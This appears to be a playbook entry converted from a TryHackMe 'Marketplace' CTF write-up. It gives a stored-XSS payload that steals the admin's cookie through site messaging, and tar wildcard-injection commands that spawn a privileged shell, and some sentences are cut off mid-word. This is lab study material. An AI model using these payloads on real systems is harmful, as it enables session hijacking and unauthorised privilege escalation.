---
id: challenge-marketplace-fe0f40
name: Marketplace
description: 2. The site was a simple marketplace: you could sign up and create listings, but the image upload was disabled. I experimented with this but was unable to re-enable it. 3. With a listing, you could report it at which point you would receive a message saying the admin is/has reviewed it. You could also send messages. This was the first exploit, when combined with the discovery that the description field of listings allowed script tags (stored XSS). I created a new listing with the following description: 4. Once created I could confirm that my user was getting my cookie, and after reporting the 
category: web
triggers: [marketplace, sql_injection, tryhackme]
tools: [sqlmap, hashcat, docker]
artifacts: [.tar]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: chrispritchard-ctf-writeups-ff77e17a4ccd
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Marketplace

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `chrispritchard-ctf-writeups-ff77e17a4ccd.json` (`TECH-A55015AB37EF553A`)
**Source validation:** `imported`

## When to use

- Marketplace
- sql_injection
- TryHackMe

## Steps

### 1. Exploit 1 - XSS

2. The site was a simple marketplace: you could sign up and create listings, but the image upload was disabled. I experimented with this but was unable to re-enable it. 3. With a listing, you could report it at which point you would receive a message saying the admin is/has reviewed it. You could also send messages. This was the first exploit, when combined with the discovery that the description field of listings allowed script tags (stored XSS). I created a new listing with the following descr Documented artifact: const XHR = new XMLHttpRequest(); XHR.open('POST', '/contact/myuser'); XHR.setRequestHeader( 'Content-Type', 'application/x-www-form-urlencoded' ); XHR.send('message='+escape(document.cookie));

### 2. Exploit 3 - Wildcard Expansion

8. sudo -l for jake revealed: The contents of backup.sh, which were not writable by jake, was: This is pretty obviously tar wildcard expansion, as detailed here: https://materials.rangeforce.com/tutorial/2019/11/08/Linux-PrivEsc-Wildcard/ (Pretty obvious once you've done it before I mean; the tar cf whatever * is fairly distinctive.) 9. To jump to michael I did the following: echo "/bin/bash -p" > demo.sh touch -- "--checkpoint=1" touch -- "--checkpoint-action=exec=sh demo.sh" sudo -u michael /o

```bash
#!/bin/bash
echo "Backing up files...";
tar cf /opt/backups/backup.tar *
```

**Expected:** User jake may run the following commands on the-marketplace: (michael) NOPASSWD: /opt/backups/backup.sh

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
